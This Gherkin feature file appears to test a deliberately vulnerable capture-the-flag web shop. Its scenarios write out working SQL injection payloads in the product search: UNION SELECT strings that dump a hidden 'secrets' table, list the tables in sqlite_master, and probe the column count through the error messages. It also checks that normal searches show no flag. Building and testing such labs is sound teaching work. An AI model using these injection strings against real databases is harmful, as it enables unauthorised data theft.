Feature: Challenge 2 - Leaky Search
  As an attacker
  I want to make the product search read other tables
  So that I can capture flag 2

  Scenario: An attacker dumps the hidden secrets table
    Given I am a visitor
    When I search for "zzz%') UNION SELECT id,value,name,0,'s','/images/products/notes.svg',0,0 FROM secrets--"
    Then the page shows the flag of challenge 2

  Scenario: An attacker lists the tables of the database
    Given I am a visitor
    When I search for "zzz%') UNION SELECT 0,name,sql,0,'t','/images/products/notes.svg',0,0 FROM sqlite_master WHERE type='table'--"
    Then the page contains "secrets"

  Scenario: The database error tells the attacker the column count is wrong
    Given I am a visitor
    When I search for "zzz%') UNION SELECT 1,2,3 --"
    Then the page contains "do not have the same number of result columns"

  Scenario Outline: A customer searches the shop
    Given I am a visitor
    When I search for "<term>"
    Then the page contains "<product>"
    And the page shows no flag

    Examples:
      | term     | product              |
      | mug      | Coffee Mug           |
      | hoodie   | CampusMart Hoodie    |
      | exam     | Exam Survival Socks  |
